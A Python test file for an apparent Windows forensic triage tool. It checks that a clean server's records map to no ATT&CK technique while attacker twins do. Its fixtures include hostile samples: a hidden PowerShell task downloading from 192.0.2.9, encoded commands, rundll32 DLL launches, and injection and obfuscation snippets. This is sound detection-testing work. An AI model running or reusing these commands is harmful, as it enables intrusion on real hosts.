"""A clean host must read as one. The rows here follow what a clean Windows Server 2022 test machine really
recorded (names changed), and each ordinary row has a twin that shows an attacker doing the same thing."""

import base64

import pytest

from afa.brief import build_brief
from afa.loader import Evidence
from afa.providers import OfflinePlanner
from afa.rootcause import build_reconstruction
from afa.tools import analyze_command_intent, map_attack

SYS = "C:\\Windows\\System32\\"


def event(eid, cmd="", process="", detail="", ts="2026-05-02T10:00:00Z", **kw):
    return {"ts": ts, "event_id": eid, "channel": "System" if eid == 7045 else "Security", "computer": "S", "user": "", "process": process,
            "parent_process": "", "cmdline": cmd, "dst_ip": "", "detail": detail or cmd, **kw}


def ids(ev, key="techniques"):
    return {t["id"] for t in map_attack(ev)[key]}


def one(eid, cmd="", process="", **kw):
    return Evidence(host_name="S", events=[event(eid, cmd, process, **kw)])


SCM = {"filter_name": "SCM Event Log Filter", "consumer_name": "SCM Event Log Consumer", "consumer_type": "NTEventLogEventConsumer",
       "query": "select * from MSFT_SCMEventLogEvent", "command": ""}
WINDOWS_MODULE = ("#requires -version 3.0\ntry { Microsoft.PowerShell.Core\\Set-StrictMode -Off } catch { }\n$script:ClassName = "
                  "'Root/Microsoft/Windows/DesiredStateConfiguration/MSFT_ScheduledTaskConfiguration'\n$names = $list -join ','\n"
                  "$parts = $text -split ';'\n\"{0}{1}\" -f $a, $b\n\"one`r`ntwo`r`nthree`tfour\"\n[Reflection.Assembly]::LoadWithPartialName('System.Web')\n"
                  "[AppDomain]::CurrentDomain.GetAssemblies()\n[DllImport(\"kernel32.dll\")]")


def clean_server():
    return Evidence(host_name="S", events=[
        event(7045, "\\SystemRoot\\System32\\drivers\\netadapter.sys", "netadapter.sys", service_name="netadapter"),
        event(4697, "C:\\Windows\\system32\\svchost.exe -k LocalService -p", "svchost.exe", service_name="CaptureService_a6083"),
        event(4697, "%SystemRoot%\\system32\\msiexec.exe /V", "msiexec.exe", service_name="msiserver"),
        event(7045, "\"C:\\Program Files (x86)\\Vendor\\Update\\updater.exe\" /svc", "updater.exe", service_name="vupdate"),
        event(4698, "cmd.exe /c D:\\jobs\\nightly.cmd", "cmd.exe", task_name="\\Nightly"),
        event(4688, "", "powershell.exe"),
        event(4688, SYS + "WindowsPowerShell\\v1.0\\powershell.exe -ExecutionPolicy Bypass -NoProfile -File C:\\ops\\backup.ps1", "powershell.exe"),
        event(4688, "rundll32.exe shell32.dll,Control_RunDLL", "rundll32.exe"),
        event(4688, "robocopy C:\\data D:\\data /e /r:1", "robocopy.exe"),
        event(4104, WINDOWS_MODULE, "powershell.exe"),
    ], wmi=[SCM], registry=[
        {"hive": "HKLM", "key": "Services\\WinDefend", "value_name": "ImagePath", "category": "service", "last_write": "",
         "value_data": "\"C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18.26110.10-0\\MsMpEng.exe\""},
        {"hive": "HKLM", "key": "Services\\nginx", "value_name": "ImagePath", "category": "service", "last_write": "", "value_data": "C:\\ProgramData\\Chocolatey\\lib\\NSSM\\tools\\nssm.exe"},
    ], processes=[{"pid": 9, "ppid": 1, "name": "setup-1.tmp", "path": "C:\\Users\\ADMINI~1\\AppData\\Local\\Temp\\setup-1.tmp", "cmdline": "", "created": "2026-05-02T10:00:00Z"}])


class TestACleanServer:
    def test_no_technique_no_root_cause_and_no_compromise(self):
        ev = clean_server()
        a, r = map_attack(ev), build_reconstruction(ev)
        assert not a["techniques"], [(t["id"], t["evidence"]) for t in a["techniques"]]
        assert not r["malicious_activity"] and r["summary"].startswith("No malicious execution was found on S.") and "does not prove the host clean" in r["summary"]
        assert "could not be determined" in r["root_cause"]
        b = build_brief(ev)
        assert b["severity"] == "None found" and "not proof of a clean host" in b["assessment"]

    def test_what_was_left_out_is_shown_with_the_reason(self):
        ordinary = {o["id"]: o for o in map_attack(clean_server())["ordinary"]}
        assert {"T1543.003", "T1053.005", "T1059.001", "T1218.011", "T1546.003", "T1036.005"} == set(ordinary)
        assert ordinary["T1543.003"]["count"] == 5 and all(o["why"] and o["evidence"] for o in ordinary.values())
        assert not any("Defender" in e for e in ordinary["T1543.003"]["evidence"])
        text = OfflinePlanner().investigate("Map this to MITRE ATT&CK", clean_server()).text
        assert "Mapped 0 ATT&CK technique(s)" in text and "so not counted" in text


@pytest.mark.parametrize("ev, technique", [
    (one(7045, "C:\\ProgramData\\sync\\agent.exe", "agent.exe", service_name="sync"), "T1543.003"),
    (one(7045, "D:\\tools\\agent.exe", "agent.exe", service_name="sync"), "T1543.003"),
    (one(7045, "C:\\Program Files\\..\\Users\\Public\\agent.exe", "agent.exe", service_name="sync"), "T1543.003"),
    (one(7045, "C:\\Windows\\Temp\\drv.sys", "drv.sys", service_name="drv"), "T1543.003"),
    (one(4697, SYS + "rundll32.exe C:\\Users\\Public\\d.dll,Run", "rundll32.exe", service_name="d"), "T1543.003"),
    (one(4698, "C:\\Users\\Public\\svchost.exe", "svchost.exe", task_name="\\U"), "T1053.005"),
    (one(4698, "powershell.exe -w hidden -c iwr http://192.0.2.9/a -OutFile a", "powershell.exe", task_name="\\U"), "T1053.005"),
    (one(4688, "powershell -nop -w hidden -enc SQBFAFgA", "powershell.exe"), "T1059.001"),
    (one(4688, "powershell -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA", "powershell.exe"), "T1027"),
    (one(4688, "powershell -ec SQBFAFgA", "powershell.exe"), "T1140"),
    (one(4688, "rundll32.exe C:\\Users\\Public\\d.dll,Run", "rundll32.exe"), "T1218.011"),
    (Evidence(host_name="S", wmi=[{**SCM, "consumer_type": "CommandLineEventConsumer", "command": "C:\\x.exe"}]), "T1546.003"),
    (Evidence(host_name="S", wmi=[{**SCM, "query": "SELECT * FROM __InstanceModificationEvent"}]), "T1546.003"),
    (one(4104, "[Reflection.Assembly]::Load($bytes).EntryPoint.Invoke($null, $null)"), "T1055"),
    (one(4104, "$p = VirtualAlloc 0 4096 12288 64; copy; CreateThread 0 0 $p 0 0 0"), "T1055"),
    (one(4104, "& (\"{2}{0}{1}\" -f 'nv','oke','I')"), "T1027"),
    (one(4104, "$c = [char]73 + [char]69 + [char]88; & $c"), "T1027"),
    (one(4104, "& ('I'+'n')  ; I`Nv`Oke-`Expr`Ession $x"), "T1027"),
    (one(4104, "$b = '" + base64.b64encode(bytes(range(7, 250, 3)) * 2).decode() + "'"), "T1027"),
])
def test_the_attackers_version_still_counts(ev, technique):
    assert technique in ids(ev), map_attack(ev)


def test_a_file_name_is_not_an_encoded_command():
    for cmd in ("robocopy C:\\a D:\\b /e SomeFolder12", "powershell -File C:\\ops\\encoder.ps1 -Reference abcd1234", "tool.exe -e abcdefgh1234"):
        assert not [i for i in analyze_command_intent(one(4688, cmd, cmd.split()[0].replace("powershell", "powershell.exe")))["items"] if i["obfuscated"]], cmd


class TestAProgramInATemporaryFolder:
    TEMP = "C:\\Users\\jdoe\\AppData\\Local\\Temp\\"

    def host(self, name="update.exe", folder=TEMP, remote="203.0.113.9:443", events=()):
        return Evidence(host_name="S", events=list(events),
                        processes=[{"pid": 9, "ppid": 1, "name": name, "path": folder + name, "cmdline": "", "created": "2026-05-02T10:00:00Z"}],
                        network=[{"process": name, "pid": 9, "remote": remote, "local": "192.0.2.5:50000", "state": "Established"}])

    def test_with_an_outside_connection_it_is_possible_and_says_what_it_is_worth(self):
        r = build_reconstruction(self.host())
        assert r["malicious_activity"] and r["malicious_basis"] == "location" and r["root_cause_confidence"] == "low"
        assert r["summary"].startswith("Possible compromise of S, not confirmed.") and "Installers and updaters do the same" in r["root_cause"]
        b = build_brief(self.host())
        assert b["severity"] == "Moderate" and "Nothing collected confirms a compromise" in b["assessment"]

    def test_without_one_it_is_listed_and_nothing_more(self):
        assert build_reconstruction(self.host(remote="10.0.0.9:443"))["malicious_basis"] == ""

    @pytest.mark.parametrize("kw", [
        {"name": "svchost.exe"},                                                              # a Windows program's name
        {"folder": "C:\\Users\\Public\\"},                                                    # where nothing is installed
        {"events": [event(7045, TEMP + "update.exe", "update.exe", service_name="u")]},        # another record ties it in
    ])
    def test_with_one_more_sign_it_is_confirmed(self, kw):
        r = build_reconstruction(self.host(**kw))
        assert r["malicious_basis"] == "evidence" and r["summary"].startswith("Confirmed compromise of S")
